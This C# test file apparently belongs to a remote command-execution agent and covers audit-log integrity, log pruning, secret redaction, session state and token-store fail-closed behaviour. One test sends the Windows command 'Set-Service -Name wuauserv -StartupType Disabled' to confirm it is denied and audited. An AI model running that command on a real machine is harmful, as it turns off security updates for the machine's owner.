        await using (TestEnv env = await TestEnv.StartAsync(new TestEnvOptions { ConnectDelayMs = 500 }))
        {
            var (openStatus, open) = await env.RequestAsync(HttpMethod.Post, "/v1/sessions", new { deviceId = "222222222", waitMs = 0 });
            string sid = Str(open, "sessionId");
            var (delStatus, _) = await env.RequestAsync(HttpMethod.Delete, $"/v1/sessions/{sid}");
            await Task.Delay(800);
            var (_, after) = await env.RequestAsync(HttpMethod.Get, $"/v1/sessions/{sid}");
            string audit = ReadAuditFiles(env.AuditSink.DirectoryPath);
            Check("def16-close-during-connect-stays-closed",
                openStatus == 201 && Str(open, "state") == "connecting" && delStatus == 200 && Str(after, "state") == "closed" &&
                !audit.Contains($"\"sessionId\":\"{sid}\",\"event\":\"session_open\"", StringComparison.Ordinal),
                $"open={openStatus}/{Str(open, "state")} after={Str(after, "state")}");
        }
    }

    // ---------- DEF-13 / DEF-20 / DEF-21 ----------
    private sealed class ManualTimeProvider : TimeProvider
    {
        private DateTimeOffset _now;
        public ManualTimeProvider(DateTimeOffset start) => _now = start;
        public override DateTimeOffset GetUtcNow() => _now;
        public void Advance(TimeSpan delta) => _now = _now.Add(delta);
    }

    private static async Task TestAuditRobustnessAsync(Action<string, bool, string?> check)
    {
        string root = Path.Combine(Path.GetTempPath(), "p2prm-def-audit-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(root);
        try
        {
            // 并发写入完整性
            string hostDir = Path.Combine(root, "host-concurrent");
            string ctrlDir = Path.Combine(root, "ctrl-concurrent");
            var hostAuditLog = new HostAuditLog(hostDir);
            var ctrlAudit = new ControllerAuditSink(ctrlDir);
            var tasks = new List<Task>();
            for (int t = 0; t < 20; t++)
            {
                int tid = t;
                tasks.Add(Task.Run(() =>
                {
                    for (int i = 0; i < 20; i++)
                    {
                        hostAuditLog.Write("exec_requested", e =>
                        {
                            e.HostAuditId = $"ha_{tid}_{i}";
                            e.JobId = $"job_{tid}_{i}";
                            e.Command = "echo hi";
                        });
                        ctrlAudit.Write("exec_finished", sessionId: "ses_c", jobId: $"job_{tid}_{i}", detail: new Dictionary<string, object?> { ["i"] = i });
                    }
                }));
            }
            await Task.WhenAll(tasks);
            int hostLines = Directory.EnumerateFiles(hostDir, "*.jsonl").Sum(f => File.ReadAllLines(f).Length);
            int ctrlLines = Directory.EnumerateFiles(ctrlDir, "*.jsonl").Sum(f => File.ReadAllLines(f).Length);
            bool hostParseOk = Directory.EnumerateFiles(hostDir, "*.jsonl").SelectMany(File.ReadAllLines).All(l =>
            {
                try { using var d = JsonDocument.Parse(l); return d.RootElement.TryGetProperty("event", out _); } catch { return false; }
            });
            bool ctrlParseOk = Directory.EnumerateFiles(ctrlDir, "*.jsonl").SelectMany(File.ReadAllLines).All(l =>
            {
                try { using var d = JsonDocument.Parse(l); return d.RootElement.TryGetProperty("event", out _); } catch { return false; }
            });
            Check("def13-audit-concurrent-writes-integrity",
                hostLines == 400 && ctrlLines == 400 && hostParseOk && ctrlParseOk && !hostAuditLog.Degraded && !ctrlAudit.Degraded,
                $"hostLines={hostLines} ctrlLines={ctrlLines} hostOk={hostParseOk} ctrlOk={ctrlParseOk}");

            // 自动清理（无需手调 PruneOldLogs）与单文件轮转
            string pruneDir = Path.Combine(root, "host-prune");
            Directory.CreateDirectory(pruneDir);
            string oldFile = Path.Combine(pruneDir, "agent-host-202001.jsonl");
            File.WriteAllText(oldFile, "{\"event\":\"old\"}\n");
            File.SetLastWriteTimeUtc(oldFile, new DateTime(2025, 9, 1, 0, 0, 0, DateTimeKind.Utc));
            var time = new ManualTimeProvider(new DateTimeOffset(2026, 1, 10, 0, 0, 0, TimeSpan.Zero));
            var pruneLog = new HostAuditLog(pruneDir, 90, time, maxFileBytes: 256);
            bool autoPruneOnStart = !File.Exists(oldFile);
            string oldFile2 = Path.Combine(pruneDir, "agent-host-202002.jsonl");
            File.WriteAllText(oldFile2, "{\"event\":\"old2\"}\n");
            File.SetLastWriteTimeUtc(oldFile2, new DateTime(2025, 9, 2, 0, 0, 0, DateTimeKind.Utc));
            time.Advance(TimeSpan.FromDays(2));
            for (int i = 0; i < 12; i++)
            {
                pruneLog.Write("exec_finished", e => { e.HostAuditId = "ha_p" + i; e.Detail = new Dictionary<string, object?> { ["pad"] = new string('x', 60) }; });
            }
            bool autoPruneOnWrite = !File.Exists(oldFile2);
            int rolledFiles = Directory.EnumerateFiles(pruneDir, "agent-host-*.jsonl").Count();
            int totalLines = Directory.EnumerateFiles(pruneDir, "agent-host-*.jsonl").Sum(f => File.ReadAllLines(f).Length);
            Check("def21-audit-auto-prune-daily-and-rotate",
                autoPruneOnStart && autoPruneOnWrite && rolledFiles > 1 && totalLines == 12,
                $"startPrune={autoPruneOnStart} writePrune={autoPruneOnWrite} files={rolledFiles} lines={totalLines}");

            // Controller 自动清理
            string ctrlPrune = Path.Combine(root, "ctrl-prune");
            Directory.CreateDirectory(ctrlPrune);
            string ctrlOld = Path.Combine(ctrlPrune, "agent-controller-202001.jsonl");
            File.WriteAllText(ctrlOld, "{\"ts\":\"2025-01-01T00:00:00Z\",\"event\":\"old\"}\n");
            File.SetLastWriteTimeUtc(ctrlOld, new DateTime(2025, 9, 1, 0, 0, 0, DateTimeKind.Utc));
            var ctrlTime = new ManualTimeProvider(new DateTimeOffset(2026, 1, 10, 0, 0, 0, TimeSpan.Zero));
            var ctrlPruneSink = new ControllerAuditSink(ctrlPrune, 90, ctrlTime);
            bool ctrlStartPrune = !File.Exists(ctrlOld);
            string ctrlOld2 = Path.Combine(ctrlPrune, "agent-controller-202002.jsonl");
            File.WriteAllText(ctrlOld2, "{\"ts\":\"2025-01-01T00:00:00Z\",\"event\":\"old2\"}\n");
            File.SetLastWriteTimeUtc(ctrlOld2, new DateTime(2025, 9, 2, 0, 0, 0, DateTimeKind.Utc));
            ctrlTime.Advance(TimeSpan.FromDays(2));
            ctrlPruneSink.Write("api_request", detail: new Dictionary<string, object?> { ["action"] = "x" });
            Check("def21-controller-audit-auto-prune", ctrlStartPrune && !File.Exists(ctrlOld2), $"start={ctrlStartPrune} write={!File.Exists(ctrlOld2)}");

            // DEF-20 关联字段：Host/Controller sessionId、commandSha256、confirmId、idempotencyKey 不误脱敏
            await using TestEnv env = await TestEnv.StartAsync(new TestEnvOptions { ConfirmTimeoutMs = 3000 });
            env.ConfirmPrompt.OnCommand = (_, _) => Task.FromResult(HostConfirmDecision.Allowed);
            var (_, open) = await env.RequestAsync(HttpMethod.Post, "/v1/sessions", new { deviceId = "222222222", waitMs = 10000 });
            string sid = Str(open, "sessionId");
            await using var ws = await TestWsClient.ConnectAsync(env.Server.Port, env.Token);
            var (_, jobId, _) = await RunJobAsync(env, ws, sid, new
            {
                command = "echo password=topsecret123",
                args = Array.Empty<string>(),
                idempotencyKey = "idem-audit-1",
                timeoutMs = 5000,
            });
            var (_, jobBody) = await env.RequestAsync(HttpMethod.Get, $"/v1/jobs/{jobId}");
            string hostAuditId = Str(jobBody.GetProperty("job"), "hostAuditId");
            string hostAudit = ReadAuditFiles(env.HostAudit.DirectoryPath);
            string ctrlAuditText = ReadAuditFiles(env.AuditSink.DirectoryPath);
            Check("def20-audit-association-and-redaction",
                hostAudit.Contains($"\"sessionId\":\"{sid}\"") &&
                hostAudit.Contains($"\"hostAuditId\":\"{hostAuditId}\"") &&
                hostAudit.Contains("\"commandSha256\":\"") &&
                hostAudit.Contains("\"confirmId\":\"cf_") &&
                !hostAudit.Contains("topsecret123", StringComparison.Ordinal) &&
                ctrlAuditText.Contains($"\"sessionId\":\"{sid}\"") &&
                ctrlAuditText.Contains("\"commandSha256\":\"") &&
                ctrlAuditText.Contains("\"idempotencyKey\":\"idem-audit-1\"") &&
                ctrlAuditText.Contains("\"confirmId\":\"cf_") &&
                !ctrlAuditText.Contains("topsecret123", StringComparison.Ordinal),
                $"host_assoc={hostAudit.Contains($"\"sessionId\":\"{sid}\"")} ctrl_sha={ctrlAuditText.Contains("\"commandSha256\":\"")} ctrl_idem={ctrlAuditText.Contains("\"idempotencyKey\":\"idem-audit-1\"")}");

            // 被拒绝请求（策略/管理员禁用）也写 exec_requested+exec_denied 且带命令信息
            env.HostSettings.AdminAllowed = false;
            var (_, deniedJob, _) = await RunJobAsync(env, ws, sid, new { command = "Set-Service -Name wuauserv -StartupType Disabled", timeoutMs = 5000 });
            string hostAudit2 = ReadAuditFiles(env.HostAudit.DirectoryPath);
            int requestedCount = hostAudit2.Split("\"event\":\"exec_requested\"").Length - 1;
            Check("def12-denied-request-audited-with-command",
                hostAudit2.Contains("\"event\":\"exec_denied\"") &&
                hostAudit2.Contains("Set-Service -Name wuauserv") &&
                hostAudit2.Contains("denied_admin_disabled") &&
                requestedCount >= 2,
                $"requested_events={requestedCount}");
        }
        finally
        {
            try { Directory.Delete(root, recursive: true); } catch { }
        }
    }

    private static Task TestTokenStoreCorruptAsync(Action<string, bool, string?> check)
    {
        string dir = Path.Combine(Path.GetTempPath(), "p2prm-token-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(dir);
        try
        {
            string path = Path.Combine(dir, "api-token.dat");
            File.WriteAllText(path, "{corrupt-not-json");
            bool threw = false;
            try
            {
                _ = new AgentTokenStore(path, new PassThroughProtector());
            }
            catch (InvalidDataException)
            {
                threw = true;
            }
            Check("def23-token-store-corrupt-fail-closed", threw);
            string missing = Path.Combine(dir, "missing-token.dat");
            var store = new AgentTokenStore(missing, new PassThroughProtector());
            string token = store.EnsureToken();
            Check("def23-token-store-missing-generates", token.Length == 64 && store.Verify(token) && File.Exists(missing));
        }
        finally
        {
            try { Directory.Delete(dir, recursive: true); } catch { }
        }
        return Task.CompletedTask;
    }
}
